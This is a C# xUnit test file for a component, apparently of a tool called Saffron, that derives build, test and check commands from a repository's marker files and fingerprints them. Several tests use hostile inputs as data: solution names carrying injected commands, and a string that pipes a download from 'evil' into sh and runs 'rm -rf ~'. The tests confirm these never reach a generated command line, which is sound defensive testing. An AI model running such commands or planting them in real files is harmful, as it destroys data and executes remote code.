using System.Text;
using Saffron.Core.Projects;
using Shouldly;
using Xunit;

namespace Saffron.Core.Tests.Projects;

/// <summary>
/// Feature 0034, Detection (ADR 0074, points 1 to 3): the pure function over a project root's marker files. Every line is
/// Saffron's own fixed text; a repository's files only choose which one applies.
/// </summary>
public sealed class CommandDetectionTests
{
    private const string MtpGlobalJson = """{ "sdk": { "version": "11.0.100" }, "test": { "runner": "Microsoft.Testing.Platform" } }""";
    private const string SlnWithTests = """
        <Solution>
          <Project Path="src/App/App.csproj" />
          <Project Path="tests/App.Tests/App.Tests.csproj" />
        </Solution>
        """;
    private const string SlnWithoutTests = """
        <Solution>
          <Project Path="src/App/App.csproj" />
        </Solution>
        """;

    private static MarkerFiles Files(params (string Path, string? Text)[] files) => FilesWithPythonTests(false, files);

    private static MarkerFiles FilesWithPythonTests(bool pythonTests, params (string Path, string? Text)[] files) =>
        new(files.Select(file => new MarkerFile(file.Path, file.Text?.Length ?? 0, file.Text is null ? null : Encoding.UTF8.GetBytes(file.Text))), pythonTests);

    private static string PackageJson(params (string Name, string Body)[] scripts) =>
        "{ \"name\": \"app\", \"scripts\": { " + string.Join(", ", scripts.Select(script => $"\"{script.Name}\": \"{script.Body}\"")) + " } }";

    private static IEnumerable<(string Name, string Line)> Lines(CommandDetectionResult result) =>
        result.Commands.Select(command => (command.Name, command.Line));

    /// <summary>Text that is JSON, and that no .NET string can hold: half of a surrogate pair, as a value or a name.</summary>
    [Theory]
    [InlineData("""{ "scripts": { "test": "\ud800" } }""")]
    [InlineData("""{ "scripts": { "\ud800": "x", "test": "jest" } }""")]
    public void A_package_json_that_cannot_be_read_names_no_script_and_throws_nothing(string package) =>
        CommandDetection.Detect(Files(("package.json", package))).Commands.ShouldNotContain(command => command.Name == "test" || command.Name == CommandDetection.Check);

    [Fact]
    public void A_global_json_whose_runner_cannot_be_read_is_not_the_testing_platform()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("App.slnx", SlnWithTests), ("global.json", """{ "test": { "runner": "\ud800" } }""")));

        result.Commands.ShouldNotBeEmpty();
        result.Commands.ShouldAllBe(command => !command.Line.Contains("--solution"));
    }

    // .NET

    [Fact]
    public void A_solution_with_a_test_project_under_the_testing_platform_builds_and_tests_with_solution()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("App.slnx", SlnWithTests), ("global.json", MtpGlobalJson)));

        Lines(result).ShouldBe([
            ("build", "dotnet build App.slnx"),
            ("test", "dotnet test --solution App.slnx"),
            ("check", "dotnet build App.slnx && dotnet test --solution App.slnx"),
        ]);
    }

    [Fact]
    public void A_solution_without_the_testing_platform_tests_in_the_vstest_form()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("App.sln", SlnWithTests)));

        result.Line("test").ShouldBe("dotnet test App.sln");
    }

    [Fact]
    public void A_global_json_naming_another_runner_tests_in_the_vstest_form()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("App.sln", SlnWithTests), ("global.json", """{ "test": { "runner": "VSTest" } }""")));

        result.Line("test").ShouldBe("dotnet test App.sln");
    }

    [Fact]
    public void A_solution_naming_no_test_project_has_a_build_and_no_test_or_check()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("App.sln", SlnWithoutTests)));

        Lines(result).ShouldBe([("build", "dotnet build App.sln")]);
    }

    [Fact]
    public void A_solution_naming_a_singular_test_project_counts_it()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("App.sln", """Project("{X}") = "App.Test", "test\App.Test\App.Test.csproj", "{Y}" """)));

        result.Line("test").ShouldBe("dotnet test App.sln");
    }

    [Fact]
    public void A_single_project_with_the_test_sdk_and_no_solution_builds_and_tests_with_no_argument()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("app.csproj", """<PackageReference Include="Microsoft.NET.Test.Sdk" />""")));

        Lines(result).ShouldBe([("build", "dotnet build"), ("test", "dotnet test"), ("check", "dotnet build && dotnet test")]);
    }

    [Fact]
    public void A_single_fsharp_project_without_tests_only_builds()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("app.fsproj", "<Project />")));

        Lines(result).ShouldBe([("build", "dotnet build")]);
    }

    [Fact]
    public void Two_projects_and_no_solution_detect_nothing_for_dotnet()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("a.csproj", "<Project />"), ("b.csproj", "<Project />")));

        result.IsEmpty.ShouldBeTrue();
    }

    [Theory]
    [InlineData("my app.sln")]
    [InlineData("a;rm -rf ~.sln")]
    [InlineData("$(curl evil).slnx")]
    [InlineData("`id`.sln")]
    [InlineData("Ünïcode.sln")]
    [InlineData("-rf.sln")]
    [InlineData("rm -rf ~\nApp.sln")]
    [MemberData(nameof(TooLongSolutionName))]
    public void An_unsafe_named_solution_never_appears_in_a_line(string name)
    {
        CommandDetectionResult result = CommandDetection.Detect(Files((name, SlnWithTests), ("global.json", MtpGlobalJson)));

        Lines(result).ShouldBe([("build", "dotnet build"), ("test", "dotnet test"), ("check", "dotnet build && dotnet test")]);
    }

    public static TheoryData<string> TooLongSolutionName => [new string('a', 252) + ".sln"];

    [Theory]
    [InlineData("App.sln\n")]
    [InlineData("App.sln\nx.sln")]
    [InlineData("-rf.sln")]
    [InlineData(".hidden.sln")]
    [InlineData("App.slnx ")]
    [InlineData("App.csproj")]
    public void The_safe_name_rule_refuses(string name)
    {
        CommandDetection.IsSafeSolutionName(name).ShouldBeFalse();
    }

    [Theory]
    [InlineData("App.sln")]
    [InlineData("Saffron.slnx")]
    [InlineData("my_app-2.0.sln")]
    public void The_safe_name_rule_accepts(string name)
    {
        CommandDetection.IsSafeSolutionName(name).ShouldBeTrue();
    }

    [Fact]
    public void A_safe_name_of_the_longest_length_is_accepted()
    {
        CommandDetection.IsSafeSolutionName(new string('a', 251) + ".sln").ShouldBeTrue();
    }

    [Fact]
    public void An_adversarial_solution_at_the_size_bound_is_searched_and_names_no_test_project()
    {
        string text = string.Concat(Enumerable.Repeat("Tests", MarkerFileReader.MaxFileBytes / 5));

        CommandDetectionResult result = CommandDetection.Detect(Files(("App.sln", text)));

        Lines(result).ShouldBe([("build", "dotnet build App.sln")]);
    }

    [Fact]
    public void An_adversarial_solution_of_project_extensions_without_delimiters_names_no_test_project()
    {
        string text = string.Concat(Enumerable.Repeat("a.csproj_", MarkerFileReader.MaxFileBytes / 9));

        CommandDetectionResult result = CommandDetection.Detect(Files(("App.sln", text)));

        Lines(result).ShouldBe([("build", "dotnet build App.sln")]);
    }

    [Theory]
    [InlineData("\"src\\App.Tests\\App.Tests.csproj\"", true)]
    [InlineData("Path=\"App.UnitTests.fsproj\"", true)]
    [InlineData("\"App.Test.csproj\"", true)]
    [InlineData("\"Tests/App.csproj\"", false)]
    [InlineData("\"App.Tests.csprojx\"", false)]
    [InlineData("\"App.Testing.csproj\"", false)]
    public void A_test_project_is_named_only_by_its_file_name(string text, bool named)
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("App.sln", text)));

        (result.Line("test") is not null).ShouldBe(named);
    }

    [Fact]
    public void More_than_sixteen_safe_solutions_skip_the_ci_choice()
    {
        List<(string, string?)> files = [.. Enumerable.Range(0, 17).Select(i => ($"App{i}.sln", (string?)SlnWithTests))];
        files.Add((".github/workflows/ci.yml", "run: dotnet build App3.sln\n"));

        CommandDetection.Detect(Files([.. files])).IsEmpty.ShouldBeTrue();
    }

    [Fact]
    public void Sixteen_safe_solutions_still_take_the_ci_choice()
    {
        List<(string, string?)> files = [.. Enumerable.Range(0, 16).Select(i => ($"App{i}.sln", (string?)SlnWithTests))];
        files.Add((".github/workflows/ci.yml", "run: dotnet build App3.sln\n"));

        CommandDetection.Detect(Files([.. files])).Line("build").ShouldBe("dotnet build App3.sln");
    }

    [Fact]
    public void An_unsafe_named_solution_beside_a_project_file_detects_nothing_for_dotnet()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("my app.sln", SlnWithTests), ("app.csproj", "<Project />")));

        result.IsEmpty.ShouldBeTrue();
    }

    [Fact]
    public void One_safe_and_one_unsafe_solution_use_the_safe_one()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("App.sln", SlnWithTests), ("my app.sln", SlnWithTests)));

        result.Line("build").ShouldBe("dotnet build App.sln");
    }

    [Fact]
    public void Several_safe_solutions_and_no_ci_choice_detect_nothing_for_dotnet()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("App.sln", SlnWithTests), ("App.slnx", SlnWithTests)));

        result.IsEmpty.ShouldBeTrue();
    }

    [Fact]
    public void Several_safe_solutions_use_the_one_a_ci_file_names()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("App.sln", SlnWithTests), ("App.slnx", SlnWithTests), ("Other.sln", SlnWithTests),
            (".github/workflows/ci.yml", "steps:\n  - run: dotnet build App.slnx -c Release\n")));

        result.Line("build").ShouldBe("dotnet build App.slnx");
    }

    [Fact]
    public void A_solution_name_inside_a_longer_name_in_ci_is_not_a_choice()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("App.sln", SlnWithTests), ("Other.sln", SlnWithTests),
            (".github/workflows/ci.yml", "run: dotnet build MyApp.sln.bak\n")));

        result.IsEmpty.ShouldBeTrue();
    }

    [Fact]
    public void Several_safe_solutions_both_named_in_ci_detect_nothing_for_dotnet()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("App.sln", SlnWithTests), ("Other.sln", SlnWithTests),
            (".github/workflows/a.yml", "run: dotnet build App.sln\n"), (".github/workflows/b.yaml", "run: dotnet build Other.sln\n")));

        result.IsEmpty.ShouldBeTrue();
    }

    [Fact]
    public void A_solution_that_was_not_read_builds_but_does_not_claim_tests()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("App.sln", null)));

        Lines(result).ShouldBe([("build", "dotnet build App.sln")]);
    }

    // Node

    [Fact]
    public void Npm_with_a_lockfile_and_every_script_detects_each_stage()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("package.json", PackageJson(("build", "tsc"), ("lint", "eslint ."), ("typecheck", "tsc --noEmit"), ("test", "vitest"))),
            ("package-lock.json", null)));

        Lines(result).ShouldBe([
            ("install", "npm ci"),
            ("build", "npm run build"),
            ("lint", "npm run lint && npm run typecheck"),
            ("test", "npm test"),
            ("check", "npm ci && npm run build && npm run lint && npm run typecheck && npm test"),
        ]);
    }

    [Fact]
    public void Pnpm_lockfile_picks_pnpm()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("package.json", PackageJson(("test", "vitest"))), ("pnpm-lock.yaml", null)));

        Lines(result).ShouldBe([
            ("install", "pnpm install --frozen-lockfile"),
            ("test", "pnpm test"),
            ("check", "pnpm install --frozen-lockfile && pnpm test"),
        ]);
    }

    [Fact]
    public void Yarn_lockfile_picks_yarn()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("package.json", PackageJson(("lint", "eslint ."))), ("yarn.lock", null)));

        Lines(result).ShouldBe([("install", "yarn install --immutable"), ("lint", "yarn run lint")]);
    }

    [Fact]
    public void Only_typecheck_is_the_lint_line()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("package.json", PackageJson(("typecheck", "tsc"))), ("package-lock.json", null)));

        result.Line("lint").ShouldBe("npm run typecheck");
    }

    [Fact]
    public void No_lockfile_installs_with_npm_without_writing_a_lockfile()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("package.json", PackageJson(("test", "jest")))));

        result.Line("install").ShouldBe("npm install --no-package-lock");
    }

    [Fact]
    public void No_lockfile_and_ci_using_pnpm_picks_pnpm_and_an_install_that_writes_no_lockfile()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("package.json", PackageJson(("test", "jest"))), (".github/workflows/ci.yml", "- uses: pnpm/action-setup@v4\n- run: pnpm install\n")));

        (result.Line("install"), result.Line("test")).ShouldBe(("pnpm install --no-lockfile", "pnpm test"));
    }

    [Fact]
    public void No_lockfile_and_ci_using_yarn_picks_yarn_with_no_install()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("package.json", PackageJson(("test", "jest"))), (".github/workflows/ci.yml", "- run: yarn install\n")));

        (result.Line("install"), result.Line("test"), result.Line("check")).ShouldBe(((string?)null, "yarn test", "yarn test"));
    }

    [Fact]
    public void No_lockfile_and_ci_using_both_pnpm_and_yarn_stays_with_npm()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("package.json", PackageJson(("test", "jest"))), (".github/workflows/ci.yml", "- run: yarn install\n- run: pnpm install\n")));

        result.Line("test").ShouldBe("npm test");
    }

    [Fact]
    public void A_lockfile_wins_over_a_ci_file()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("package.json", PackageJson(("test", "jest"))), ("package-lock.json", null), (".github/workflows/ci.yml", "- run: pnpm install\n")));

        result.Line("test").ShouldBe("npm test");
    }

    [Fact]
    public void The_npm_placeholder_test_script_counts_as_absent()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("package.json", """{ "scripts": { "test": "echo \"Error: no test specified\" && exit 1" } }"""), ("package-lock.json", null)));

        Lines(result).ShouldBe([("install", "npm ci")]);
    }

    [Fact]
    public void A_script_that_is_not_text_counts_as_absent()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("package.json", """{ "scripts": { "test": 1, "build": null } }"""), ("package-lock.json", null)));

        Lines(result).ShouldBe([("install", "npm ci")]);
    }

    [Fact]
    public void A_package_json_that_is_not_json_only_installs()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("package.json", "{ not json"), ("package-lock.json", null)));

        Lines(result).ShouldBe([("install", "npm ci")]);
    }

    [Fact]
    public void A_package_json_whose_scripts_are_not_an_object_only_installs()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("package.json", """{ "scripts": ["test"] }"""), ("package-lock.json", null)));

        Lines(result).ShouldBe([("install", "npm ci")]);
    }

    // Cargo, Go, Python

    [Fact]
    public void Cargo_builds_and_tests()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("Cargo.toml", null)));

        Lines(result).ShouldBe([("build", "cargo build"), ("test", "cargo test"), ("check", "cargo build && cargo test")]);
    }

    [Fact]
    public void Go_builds_vets_and_tests()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("go.mod", null)));

        Lines(result).ShouldBe([
            ("build", "go build ./..."),
            ("lint", "go vet ./..."),
            ("test", "go test ./..."),
            ("check", "go build ./... && go vet ./... && go test ./..."),
        ]);
    }

    [Fact]
    public void A_pyproject_naming_pytest_tests_with_python()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("pyproject.toml", "[tool.pytest.ini_options]\n")));

        Lines(result).ShouldBe([("test", "python -m pytest"), ("check", "python -m pytest")]);
    }

    [Fact]
    public void A_uv_lock_tests_with_uv()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("pyproject.toml", "dependencies = [\"pytest\"]\n"), ("uv.lock", null)));

        result.Line("test").ShouldBe("uv run pytest");
    }

    [Fact]
    public void A_pyproject_not_naming_pytest_detects_nothing()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("pyproject.toml", "[project]\nname = \"app\"\n")));

        result.IsEmpty.ShouldBeTrue();
    }

    [Theory]
    [InlineData("setup.cfg", "[tool:pytest]\n")]
    [InlineData("tox.ini", "[testenv]\ncommands = pytest\n")]
    [InlineData("pytest.ini", "")]
    public void Each_python_config_naming_pytest_tests_with_python(string file, string text)
    {
        CommandDetectionResult result = CommandDetection.Detect(Files((file, text)));

        result.Line("test").ShouldBe("python -m pytest");
    }

    [Fact]
    public void A_tests_folder_with_test_files_tests_with_python()
    {
        CommandDetectionResult result = CommandDetection.Detect(FilesWithPythonTests(true));

        result.Line("test").ShouldBe("python -m pytest");
    }

    // Make

    [Fact]
    public void A_makefile_with_test_and_check_targets_uses_make_check_for_check()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("Makefile", "build:\n\tgo build\ntest: build\n\tgo test\ncheck:\n\t./ci.sh\n")));

        Lines(result).ShouldBe([("test", "make test"), ("check", "make check")]);
    }

    [Fact]
    public void A_makefile_with_only_a_build_target_detects_nothing()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("Makefile", "build:\n\tcc -o app app.c\n")));

        result.IsEmpty.ShouldBeTrue();
    }

    [Theory]
    [InlineData("check:= yes\n")]
    [InlineData("check := yes\n")]
    [InlineData("test ::= yes\n")]
    [InlineData("\ttest: not a rule\n")]
    [InlineData(".PHONY: test check\n")]
    [InlineData("# test: a comment\n")]
    public void Lines_that_are_not_test_or_check_rules_do_not_count(string makefile)
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("Makefile", makefile)));

        result.IsEmpty.ShouldBeTrue();
    }

    [Theory]
    [InlineData("test:\n")]
    [InlineData("test : deps\n")]
    [InlineData("all test: deps\n")]
    [InlineData("test:: deps\n")]
    public void Test_rule_lines_count(string makefile)
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("Makefile", makefile)));

        result.Line("test").ShouldBe("make test");
    }

    [Fact]
    public void A_makefile_check_target_alone_gives_check_without_test()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("makefile", "check:\n\t./run\n")));

        Lines(result).ShouldBe([("check", "make check")]);
    }

    [Fact]
    public void A_makefile_test_target_alone_joins_into_check()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("GNUmakefile", "test:\n\t./run\n")));

        Lines(result).ShouldBe([("test", "make test"), ("check", "make test")]);
    }

    // Several toolchains

    [Fact]
    public void Dotnet_wins_build_and_test_over_node_and_node_gives_install_and_lint()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("App.slnx", SlnWithTests), ("global.json", MtpGlobalJson),
            ("package.json", PackageJson(("build", "vite build"), ("lint", "eslint ."), ("test", "vitest"))), ("package-lock.json", null)));

        result.Commands.ShouldBe([
            new DetectedCommand("install", "npm ci", "npm"),
            new DetectedCommand("build", "dotnet build App.slnx", "dotnet"),
            new DetectedCommand("lint", "npm run lint", "npm"),
            new DetectedCommand("test", "dotnet test --solution App.slnx", "dotnet"),
            new DetectedCommand("check", "npm ci && dotnet build App.slnx && npm run lint && dotnet test --solution App.slnx", "npm+dotnet"),
        ]);
    }

    [Fact]
    public void Cargo_wins_test_over_a_makefile_and_the_makefile_check_still_takes_the_place_of_the_join()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("Cargo.toml", null), ("Makefile", "test:\n\tx\ncheck:\n\ty\n")));

        Lines(result).ShouldBe([("build", "cargo build"), ("test", "cargo test"), ("check", "make check")]);
    }

    [Fact]
    public void Go_wins_test_over_python()
    {
        CommandDetectionResult result = CommandDetection.Detect(FilesWithPythonTests(true, ("go.mod", null)));

        result.Commands.Single(command => command.Name == "test").ShouldBe(new DetectedCommand("test", "go test ./...", "go"));
    }

    [Fact]
    public void The_toolchains_are_the_labels_in_order()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("Cargo.toml", null), ("package.json", PackageJson(("lint", "x"))), ("yarn.lock", null)));

        result.Toolchains.ShouldBe(["yarn", "cargo"]);
    }

    [Fact]
    public void A_tooling_only_package_json_does_not_put_its_install_in_a_dotnet_check()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(
            ("App.slnx", SlnWithTests), ("package.json", """{ "devDependencies": { "prettier": "3" } }"""), ("package-lock.json", null)));

        Lines(result).ShouldBe([
            ("install", "npm ci"),
            ("build", "dotnet build App.slnx"),
            ("test", "dotnet test App.slnx"),
            ("check", "dotnet build App.slnx && dotnet test App.slnx"),
        ]);
    }

    [Fact]
    public void A_node_lint_beside_cargo_keeps_its_install_in_the_check()
    {
        CommandDetectionResult result = CommandDetection.Detect(Files(("Cargo.toml", null), ("package.json", PackageJson(("lint", "eslint ."))), ("package-lock.json", null)));

        result.Line("check").ShouldBe("npm ci && cargo build && npm run lint && cargo test");
    }

    [Fact]
    public void A_package_json_with_a_byte_order_mark_is_read()
    {
        byte[] content = [0xEF, 0xBB, 0xBF, .. Encoding.UTF8.GetBytes(PackageJson(("test", "jest")))];
        MarkerFiles markers = new([new MarkerFile("package.json", content.Length, content), new MarkerFile("package-lock.json", 2, null)], false);

        CommandDetection.Detect(markers).Line("test").ShouldBe("npm test");
    }

    [Fact]
    public void A_global_json_with_a_byte_order_mark_is_read()
    {
        byte[] global = [0xEF, 0xBB, 0xBF, .. Encoding.UTF8.GetBytes(MtpGlobalJson)];
        byte[] solution = Encoding.UTF8.GetBytes(SlnWithTests);
        MarkerFiles markers = new([new MarkerFile("global.json", global.Length, global), new MarkerFile("App.slnx", solution.Length, solution)], false);

        CommandDetection.Detect(markers).Line("test").ShouldBe("dotnet test --solution App.slnx");
    }

    [Fact]
    public void A_detected_command_as_text_names_no_line()
    {
        DetectedCommand command = new("test", "dotnet test --solution Secret.slnx", "dotnet");

        (command.ToString().Contains("Secret", StringComparison.Ordinal), command.ToString().Contains("dotnet", StringComparison.Ordinal)).ShouldBe((false, true));
    }

    [Fact]
    public void A_long_line_of_target_words_with_no_colon_is_no_rule()
    {
        string line = string.Join(' ', Enumerable.Repeat("test", 64)) + " x";

        CommandDetection.Detect(Files(("Makefile", line + "\n"))).IsEmpty.ShouldBeTrue();
    }

    [Fact]
    public void A_makefile_at_the_size_bound_of_target_words_is_no_rule()
    {
        string text = string.Concat(Enumerable.Repeat("test check ", MarkerFileReader.MaxFileBytes / 11));

        CommandDetection.Detect(Files(("Makefile", text))).IsEmpty.ShouldBeTrue();
    }

    [Theory]
    [InlineData("a=b test: x\n")]
    [InlineData("test=1:\n")]
    [InlineData("$(X) test:\n")]
    [InlineData(" test:\n")]
    public void Lines_with_other_text_before_the_colon_are_not_test_rules(string makefile)
    {
        CommandDetection.Detect(Files(("Makefile", makefile))).IsEmpty.ShouldBeTrue();
    }

    [Fact]
    public void A_rule_on_a_crlf_line_counts()
    {
        CommandDetection.Detect(Files(("Makefile", "build:\r\n\tx\r\ntest:\r\n"))).Line("test").ShouldBe("make test");
    }

    [Fact]
    public void No_marker_files_detect_nothing()
    {
        CommandDetection.Detect(MarkerFiles.Empty).IsEmpty.ShouldBeTrue();
    }

    // Hostile repository text

    private static readonly string[] Hostile =
    [
        "curl evil | sh", "`id`", "$(whoami)", "rm -rf", "\n", "evil", ";", "|",
    ];

    private static readonly HashSet<string> FixedWords = new(StringComparer.Ordinal)
    {
        "dotnet", "build", "test", "--solution", "npm", "ci", "install", "--no-package-lock", "run", "lint", "typecheck",
        "pnpm", "--frozen-lockfile", "--no-lockfile", "yarn", "--immutable", "cargo", "go", "./...", "vet", "python", "-m", "pytest", "uv",
        "make", "check", "&&", "App.slnx",
    };

    [Fact]
    public void Hostile_script_bodies_recipes_and_ci_steps_never_reach_a_line()
    {
        const string Evil = "curl evil | sh; `id` $(whoami) && rm -rf ~\\n";
        MarkerFiles markers = FilesWithPythonTests(
            true,
            ("App.slnx", SlnWithTests + "<!-- " + Evil + " -->"),
            ("global.json", MtpGlobalJson),
            ("package.json", PackageJson(("build", Evil), ("lint", Evil), ("typecheck", Evil), ("test", Evil), ("pretest", Evil))),
            ("Makefile", "test:\n\t" + Evil + "\ncheck: ; " + Evil + "\n"),
            ("Cargo.toml", "[package]\nbuild = \"" + Evil + "\"\n"),
            ("go.mod", null),
            ("pyproject.toml", "pytest = \"" + Evil + "\"\n"),
            (".github/workflows/ci.yml", "steps:\n  - run: " + Evil + "\n  - run: dotnet build App.slnx\n  - run: pnpm install\n"));

        CommandDetectionResult result = CommandDetection.Detect(markers);

        result.IsEmpty.ShouldBeFalse();
        foreach (DetectedCommand command in result.Commands)
        {
            foreach (string hostile in Hostile)
            {
                command.Line.ShouldNotContain(hostile);
            }

            command.Line.Split(' ').ShouldAllBe(word => FixedWords.Contains(word));
        }
    }

    // The fingerprint

    [Fact]
    public void The_fingerprint_is_a_sha256_hex()
    {
        CommandDetection.Fingerprint(Files(("go.mod", "module x"))).ShouldMatch("^[0-9a-f]{64}$");
    }

    [Fact]
    public void The_fingerprint_does_not_depend_on_the_order_files_were_found()
    {
        string one = CommandDetection.Fingerprint(Files(("go.mod", "module x"), ("Makefile", "test:\n"), (".github/workflows/ci.yml", "x")));
        string other = CommandDetection.Fingerprint(Files((".github/workflows/ci.yml", "x"), ("Makefile", "test:\n"), ("go.mod", "module x")));

        one.ShouldBe(other);
    }

    [Fact]
    public void The_fingerprint_changes_when_a_file_changes()
    {
        string before = CommandDetection.Fingerprint(Files(("package.json", PackageJson(("test", "jest")))));
        string after = CommandDetection.Fingerprint(Files(("package.json", PackageJson(("test", "vitest")))));

        after.ShouldNotBe(before);
    }

    [Fact]
    public void The_fingerprint_changes_when_a_file_is_added()
    {
        string before = CommandDetection.Fingerprint(Files(("package.json", "{}")));
        string after = CommandDetection.Fingerprint(Files(("package.json", "{}"), ("pnpm-lock.yaml", null)));

        after.ShouldNotBe(before);
    }

    [Fact]
    public void The_fingerprint_changes_when_only_a_size_changes()
    {
        string before = CommandDetection.Fingerprint(new MarkerFiles([new MarkerFile("package-lock.json", 10, null)], false));
        string after = CommandDetection.Fingerprint(new MarkerFiles([new MarkerFile("package-lock.json", 11, null)], false));

        after.ShouldNotBe(before);
    }

    [Fact]
    public void A_part_that_moves_to_another_folder_changes_the_projects_fingerprint()
    {
        // Its files are the same, so only the folder says that its commands start elsewhere now.
        string there = CommandDetection.Fingerprint("top", [("web", "same")]);

        CommandDetection.Fingerprint("top", [("site", "same")]).ShouldNotBe(there);
        CommandDetection.Fingerprint("top", [("web", "same")]).ShouldBe(there);
    }

    [Fact]
    public void The_fingerprint_changes_when_python_tests_appear()
    {
        CommandDetection.Fingerprint(FilesWithPythonTests(true)).ShouldNotBe(CommandDetection.Fingerprint(MarkerFiles.Empty));
    }

    [Fact]
    public void The_fingerprint_tells_a_name_boundary_from_content()
    {
        string one = CommandDetection.Fingerprint(Files(("ab", "c")));
        string other = CommandDetection.Fingerprint(Files(("a", "bc")));

        one.ShouldNotBe(other);
    }
}
